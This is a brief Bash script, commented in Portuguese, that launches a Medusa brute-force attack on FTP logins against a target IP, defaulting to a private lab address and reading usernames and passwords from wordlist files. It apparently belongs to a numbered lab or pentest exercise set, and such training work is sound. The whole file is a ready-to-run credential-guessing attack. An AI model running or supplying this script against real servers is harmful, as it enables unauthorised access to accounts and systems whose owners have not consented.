#!/bin/bash
# Ataque de força bruta em FTP com Medusa
# Uso: ./02_bruteforce_ftp_medusa.sh <IP_DO_ALVO>

ALVO="${1:-192.168.100.10}"
DIR="$(dirname "$0")/../wordlists"

echo "[*] Iniciando força bruta FTP em $ALVO ..."
medusa -h "$ALVO" \
       -U "$DIR/usuarios_ftp.txt" \
       -P "$DIR/senhas_ftp.txt" \
       -M ftp \
       -t 4
